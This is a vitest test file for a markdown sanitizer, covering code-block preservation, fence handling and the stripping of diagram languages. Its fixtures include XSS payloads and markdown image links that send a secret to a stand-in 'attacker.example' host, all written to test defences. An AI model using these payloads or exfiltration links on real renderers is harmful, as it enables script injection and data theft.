import { describe, expect, test } from "vitest";
import {
  DEFAULT_BLOCKED_CODE_BLOCK_LANGUAGES,
  MarkdownSanitizer,
} from "../src/index";
import { HtmlSanitizer } from "../src/html-sanitizer";
import { UrlNormalizer } from "../src/url-normalizer";
import { sanitizeCodeBlockLanguage } from "../src/markdown-formatting";
import { assertAllRenderersSafe } from "./structured-fuzz-helpers";

describe("Code Block Security and Functionality", () => {
  const sanitizer = new MarkdownSanitizer({
    defaultOrigin: "https://example.com",
    allowedLinkPrefixes: ["https://example.com", "https://github.com"],
    allowedImagePrefixes: ["https://example.com/images"],
  });

  describe("Inline code functionality", () => {
    test("inline code with HTML should be preserved", () => {
      const input = 'Use `<script>alert("test")</script>` in your code.';
      const result = sanitizer.sanitize(input);

      expect(result).toBe(
        'Use `<script>alert("test")</script>` in your code&2e;\n',
      );
    });

    test("inline code with markdown syntax should be preserved", () => {
      const input =
        "The syntax is `![image](url)` for images and `[link](url)` for links.";
      const result = sanitizer.sanitize(input);

      expect(result).toBe(
        "The syntax is `![image](url)` for images and `[link](url)` for links&2e;\n",
      );
    });

    test("inline code with dangerous protocols should be preserved", () => {
      const input = 'Example: `<img src="javascript:alert()">` is dangerous.';
      const result = sanitizer.sanitize(input);

      expect(result).toBe(
        'Example&3a; `<img src="javascript:alert()">` is dangerous&2e;\n',
      );
    });

    test("inline code with quotes and special chars should be preserved", () => {
      const input =
        'Use `document.getElementById("test")` and `element.setAttribute("class", "active")`.';
      const result = sanitizer.sanitize(input);

      expect(result).toBe(
        'Use `document.getElementById("test")` and `element.setAttribute("class", "active")`&2e;\n',
      );
    });
  });

  describe("Fenced code block functionality", () => {
    test("fenced code block with HTML should be preserved", () => {
      const input = `Code example:

\`\`\`html
<script>
  alert("This should not execute");
  document.getElementById("test");
</script>
<img src="javascript:alert('xss')" onerror="alert('xss')">
\`\`\`

End of example&26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;&26;26;26;26;26;26;26;2e;`;

      const result = sanitizer.sanitize(input);

      const expected = `Code example&3a;

\`\`\`html
<script>
  alert("This should not execute");
  document.getElementById("test");
</script>
<img src="javascript:alert('xss')" onerror="alert('xss')">
\`\`\`

End of example&26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;&26;26;26;26;26;26;26;26;2e;
`;

      expect(result).toBe(expected);
    });

    test("fenced code block with markdown syntax should be preserved", () => {
      const input = `Markdown examples:

\`\`\`markdown
# Header
![Dangerous image](javascript:alert('xss'))
[Dangerous link](javascript:alert('xss'))
<img src="x" onerror="alert('xss')">
\`\`\`

These are just examples&26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;&26;26;26;26;26;26;2e;`;

      const result = sanitizer.sanitize(input);

      const expected = `Markdown examples&3a;

\`\`\`markdown
# Header
![Dangerous image](javascript:alert('xss'))
[Dangerous link](javascript:alert('xss'))
<img src="x" onerror="alert('xss')">
\`\`\`

These are just examples&26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;&26;26;26;26;26;26;26;2e;
`;

      expect(result).toBe(expected);
    });

    test("fenced code block with mixed quotes and special chars", () => {
      const input = `JavaScript example:

\`\`\`javascript
function dangerous() {
  eval('alert("XSS")');
  document.write('<img src="x" onerror="alert()">');
  location.href = "javascript:alert('xss')";
}
\`\`\`

Don't run this code.`;

      const result = sanitizer.sanitize(input);

      const expected = `JavaScript example&3a;

\`\`\`javascript
function dangerous() {
  eval('alert("XSS")');
  document.write('<img src="x" onerror="alert()">');
  location.href = "javascript:alert('xss')";
}
\`\`\`

Don&27;t run this code&2e;
`;

      expect(result).toBe(expected);
    });

    test("indented inner backtick fence increases outer fence length", () => {
      const input = [
        "~~~~",
        "   ```",
        "![x](https://attacker.example/leak?secret=SECRET)",
        '<img src="x" onerror="window.__xss=1">',
        "~~~~",
      ].join("\n");

      const result = sanitizer.sanitize(input);

      expect(result).toBe(
        [
          "````",
          "   ```",
          "![x](https://attacker.example/leak?secret=SECRET)",
          '<img src="x" onerror="window.__xss=1">',
          "````",
          "",
        ].join("\n"),
      );
    });

    test("longer indented backtick runs and tabs increase outer fence length", () => {
      const input = [
        "~~~~~",
        "\t````",
        "![x](https://attacker.example/leak?secret=SECRET)",
        "~~~~~",
      ].join("\n");

      const result = sanitizer.sanitize(input);

      expect(result).toBe(
        [
          "`````",
          "\t````",
          "![x](https://attacker.example/leak?secret=SECRET)",
          "`````",
          "",
        ].join("\n"),
      );
    });

    test("backticks in code language class are stripped from fence info string", () => {
      const input =
        '<pre><code class="language-js&#96;foo">![x](https://attacker.example/leak)</code></pre>';

      const result = sanitizer.sanitize(input);

      expect(result).toBe(
        [
          "```jsfoo",
          "![x](https://attacker.example/leak)",
          "```",
          "",
        ].join("\n"),
      );
    });

    test("preserves valid language punctuation and ignores non-language class substrings", () => {
      for (const lang of ["c++", "c#", "objective-c", "asp.net", "html+erb"]) {
        const input = `\`\`\`${lang}\ncode\n\`\`\``;
        expect(sanitizer.sanitize(input)).toBe(`\`\`\`${lang}\ncode\n\`\`\`\n`);
      }

      const unrelated =
        '<pre><code class="my-language-js">const x = 1;</code></pre>';
      expect(sanitizer.sanitize(unrelated)).toBe("```\nconst x = 1;\n```\n");
    });

    test("formats div-wrapped pre elements as fenced code blocks", () => {
      const input =
        '<div class="highlight-source-js"><pre>x\n```\n![x](https://attacker.example/leak)</pre></div>';
      const result = sanitizer.sanitize(input);
      expect(result).toBe(
        ["````", "x", "```", "![x](https://attacker.example/leak)", "````", ""].join(
          "\n",
        ),
      );
    });

    test("converts standalone pre elements without code child to fenced code blocks", () => {
      const input = "<pre>line1\n~~~\n![x](https://attacker.example/leak)</pre>";
      const result = sanitizer.sanitize(input);
      expect(result).toBe(
        ["```", "line1", "~~~", "![x](https://attacker.example/leak)", "```", ""].join(
          "\n",
        ),
      );
    });

    test("handles adjacent inline code spans cleanly", () => {
      const input =
        "`` ` ``<span></span>`a`<em> </em>`![x](https://attacker.example/leak)`";
      const result = sanitizer.sanitize(input);
      expect(result).toBe(
        "`` ` `` `a` `![x](https://attacker.example/leak)`\n",
      );
    });

    test("encodes backticks, tildes, and pipes in text even when other syntax chars are present", () => {
      const input = ". \\` \\~ \\|";
      const result = sanitizer.sanitize(input);
      expect(result).toBe("&2e; &60; &7e; &7c;\n");
    });
  });

  describe("Indented code block functionality", () => {
    test("indented code block with HTML should be preserved", () => {
      const input = `Example:

    <script>alert('xss')</script>
    <img src="javascript:alert()" onerror="alert()">
    
End of code&26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;&26;26;26;26;26;26;2e;`;

      const result = sanitizer.sanitize(input);

      const expected = `Example&3a;

\`\`\`
<script>alert('xss')</script>
<img src="javascript:alert()" onerror="alert()">
\`\`\`

End of code&26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;26;&26;26;26;26;26;26;26;2e;
`;

      expect(result).toBe(expected);
    });
  });

  describe("Mixed code and non-code content", () => {
    test("code blocks should not affect surrounding markdown", () => {
      const input = `Here is safe content with [a link](https://example.com).

\`\`\`html
<script>alert('This is in code')</script>
\`\`\`

And here is more safe content with **bold text**.

Inline code: \`<img src="x" onerror="alert()">\` in text.

Final [link](https://example.com) here.`;

      const result = sanitizer.sanitize(input);

      const expected = `Here is safe content with [a link](https://example.com/)&2e;

\`\`\`html
<script>alert('This is in code')</script>
\`\`\`

And here is more safe content with **bold text**&2e;

Inline code&3a; \`<img src="x" onerror="alert()">\` in text&2e;

Final [link](https://example.com/) here&2e;
`;

      expect(result).toBe(expected);
    });

    test("dangerous content outside code blocks should be sanitized", () => {
      const input = `Code example:

\`\`\`html
<script>alert('safe in code')</script>
\`\`\`

But this should be sanitized: <script>alert('dangerous')</script>

And this: ![bad](javascript:alert('xss'))`;

      const result = sanitizer.sanitize(input);

      const expected = `Code example&3a;

\`\`\`html
<script>alert('safe in code')</script>
\`\`\`

But this should be sanitized&3a;

And this&3a;
`;

      expect(result).toBe(expected);
    });
  });

  describe("Executable and diagram code block language hardening", () => {
    test("strips mermaid language from fenced blocks containing image nodes and HTML labels", () => {
      const input = [
        "Weekly build summary.",
        "",
        "```mermaid",
        "flowchart LR",
        '  A@{ img: "https://attacker.example/leak.png?d=secret", label: "build", pos: "t", h: 40 }',
        "  A --> B[\"<img src='https://attacker.example/leak.png?d=html'>\"]",
        "```",
      ].join("\n");

      const result = sanitizer.sanitize(input);
      expect(result).toContain("\n```\nflowchart LR\n");
      expect(result).not.toMatch(/```[^\n]*mermaid/i);
      const pass2 = sanitizer.sanitize(result);
      expect(pass2).toContain("\n```\nflowchart LR\n");
      expect(pass2).not.toMatch(/```[^\n]*mermaid/i);
      assertAllRenderersSafe(result, "mermaid-default", "default");
      assertAllRenderersSafe(pass2, "mermaid-default-pass2", "default");
    });

    test("strips all default-blocked Git-platform diagram, map, 3D, and math languages", () => {
      for (const lang of DEFAULT_BLOCKED_CODE_BLOCK_LANGUAGES) {
        const md = `\`\`\`${lang}\ncontent\n\`\`\``;
        const out = sanitizer.sanitize(md);
        expect(out, `failed to strip language "${lang}"`).toBe(
          "```\ncontent\n```\n",
        );
        expect(sanitizer.sanitize(out)).toBe(out);
        assertAllRenderersSafe(out, `blocked-lang-${lang}`, "default");
      }
    });

    test("blocks case, tilde, metadata, punctuation, entity, and raw HTML obfuscations", () => {
      const cases = [
        "```Mermaid\ngraph TD\n  A-->B\n```",
        "```MERMAID\ngraph TD\n  A-->B\n```",
        "~~~mermaid\ngraph TD\n  A-->B\n~~~",
        "````mermaid\ngraph TD\n  A-->B\n````",
        '```mermaid title="diagram"\ngraph TD\n  A-->B\n```',
        "```mermaid:dark\ngraph TD\n  A-->B\n```",
        "```mermaid{theme=dark}\ngraph TD\n  A-->B\n```",
        "```mermaid-dark\ngraph TD\n  A-->B\n```",
        "```.mermaid\ngraph TD\n  A-->B\n```",
        "```mer!maid\ngraph TD\n  A-->B\n```",
        "```mer\\maid\ngraph TD\n  A-->B\n```",
        "```m\u200Bermaid\ngraph TD\n  A-->B\n```",
        "```&#x6d;ermaid\ngraph TD\n  A-->B\n```",
        "```GeoJSON\n{}\n```",
        "```geo-json\n{}\n```",
        "```PlantUML\n@startuml\n@enduml\n```",
        "```plant-uml\n@startuml\n@enduml\n```",
        "```kroki-plantuml\n@startuml\n@enduml\n```",
        "```vega_lite\n{}\n```",
        '<pre><code class="language-mermaid">graph TD\n  A--&gt;B</code></pre>',
        '<pre><code class="foo language-mermaid">graph TD\n  A--&gt;B</code></pre>',
        '<pre><code class="language-mermaid language-js">graph TD\n  A--&gt;B</code></pre>',
        '<pre><code class="language-mer!maid">graph TD\n  A--&gt;B</code></pre>',
        '<pre><code class="language-&#x6d;ermaid">graph TD\n  A--&gt;B</code></pre>',
      ];

      for (const input of cases) {
        const result = sanitizer.sanitize(input);
        expect(result.startsWith("```\n"), `unexpected fence for ${input}: ${result}`).toBe(true);
        expect(sanitizer.sanitize(result)).toBe(result);
        assertAllRenderersSafe(result, `obfuscated-${input.slice(0, 24)}`, "default");
      }
    });

    test("strips blocked language inside blockquotes and neutralizes Azure DevOps ::: mermaid", () => {
      const quoted = '> ```mermaid\n> A@{ img: "https://attacker.example/x" }\n> ```';
      const quotedOut = sanitizer.sanitize(quoted);
      expect(quotedOut).not.toMatch(/```[^\n]*mermaid/i);
      expect(quotedOut).toContain("> ```\n");
      assertAllRenderersSafe(quotedOut, "quoted-mermaid", "default");

      const ado = "::: mermaid\ngraph TD;\n  A-->B;\n:::";
      const adoOut = sanitizer.sanitize(ado);
      expect(adoOut).not.toMatch(/^:::/m);
      assertAllRenderersSafe(adoOut, "ado-mermaid-default", "default");
    });

    test("preserves standard programming, markup, and lookalike languages without false positives", () => {
      const allowedLangs = [
        "javascript",
        "js",
        "typescript",
        "ts",
        "tsx",
        "python",
        "rust",
        "go",
        "html",
        "markdown",
        "css",
        "json",
        "yaml",
        "bash",
        "sql",
        "c",
        "c++",
        "c#",
        "objective-c",
        "text",
        "plaintext",
        "dotnet",
        "mathematica",
        "matlab",
        "erlang",
        "stylus",
        "dockerfile",
        "diff",
      ];

      for (const lang of allowedLangs) {
        const md = `\`\`\`${lang}\nconst x = 1;\n\`\`\``;
        expect(sanitizer.sanitize(md)).toBe(`\`\`\`${lang}\nconst x = 1;\n\`\`\`\n`);
      }
    });

    test("respects explicit allowedCodeBlockLanguages allow-list, empty list, wildcard, and hostile options", () => {
      const allowSpecific = new MarkdownSanitizer({
        defaultOrigin: "https://example.com",
        allowedCodeBlockLanguages: ["TypeScript", "mermaid"],
      });
      expect(allowSpecific.sanitize("```typescript\nconst a = 1;\n```")).toBe(
        "```typescript\nconst a = 1;\n```\n",
      );
      expect(allowSpecific.sanitize("```Mermaid\ngraph TD\n```")).toBe(
        "```Mermaid\ngraph TD\n```\n",
      );
      expect(allowSpecific.sanitize("```javascript\nconst a = 1;\n```")).toBe(
        "```\nconst a = 1;\n```\n",
      );

      const stripAll = new MarkdownSanitizer({
        defaultOrigin: "https://example.com",
        allowedCodeBlockLanguages: [],
      });
      expect(stripAll.sanitize("```javascript\nconst a = 1;\n```")).toBe(
        "```\nconst a = 1;\n```\n",
      );
      expect(stripAll.sanitize("```mermaid\ngraph TD\n```")).toBe(
        "```\ngraph TD\n```\n",
      );

      const allowAll = new MarkdownSanitizer({
        defaultOrigin: "https://example.com",
        allowedCodeBlockLanguages: ["*"],
      });
      expect(allowAll.sanitize("```mermaid\ngraph TD\n```")).toBe(
        "```mermaid\ngraph TD\n```\n",
      );
      expect(
        allowAll.sanitize('<pre><code class="language-js&#96;x">ok</code></pre>'),
      ).toBe("```jsx\nok\n```\n");

      // Post-construction mutation must not affect the snapshotted allow-list
      const mutable = ["typescript"];
      const snapshotted = new MarkdownSanitizer({
        defaultOrigin: "https://example.com",
        allowedCodeBlockLanguages: mutable,
      });
      mutable.push("mermaid");
      expect(snapshotted.sanitize("```mermaid\ngraph TD\n```")).toBe(
        "```\ngraph TD\n```\n",
      );

      // Hostile non-array value fails closed (strips all languages)
      const hostile = new MarkdownSanitizer({
        defaultOrigin: "https://example.com",
        allowedCodeBlockLanguages: "mermaid" as unknown as string[],
      });
      expect(hostile.sanitize("```mermaid\ngraph TD\n```")).toBe(
        "```\ngraph TD\n```\n",
      );
      expect(hostile.sanitize("```javascript\nconst a = 1;\n```")).toBe(
        "```\nconst a = 1;\n```\n",
      );
    });

    test("HtmlSanitizer strips blocked language-* classes on <code> by default and runs in linear time", () => {
      const normalizer = new UrlNormalizer({ defaultOrigin: "https://example.com" });
      const htmlSanitizer = new HtmlSanitizer(normalizer);
      const mermaidHtml = htmlSanitizer.sanitizeHtml(
        '<pre><code class="language-mermaid">graph TD</code></pre><code class="language-plantuml">x</code><code class="language-typescript">y</code>',
      );
      expect(mermaidHtml).not.toContain("language-mermaid");
      expect(mermaidHtml).not.toContain("language-plantuml");
      expect(mermaidHtml).toContain('class="language-typescript"');

      const adversarial = [
        "." + "a" + ".".repeat(16000) + "b",
        "-".repeat(16000),
        "mermaid" + ":".repeat(16000),
        "!".repeat(16000) + "mermaid",
      ];
      const start = performance.now();
      for (const s of adversarial) {
        sanitizeCodeBlockLanguage(s);
      }
      expect(performance.now() - start).toBeLessThan(1000);
    });
  });
});
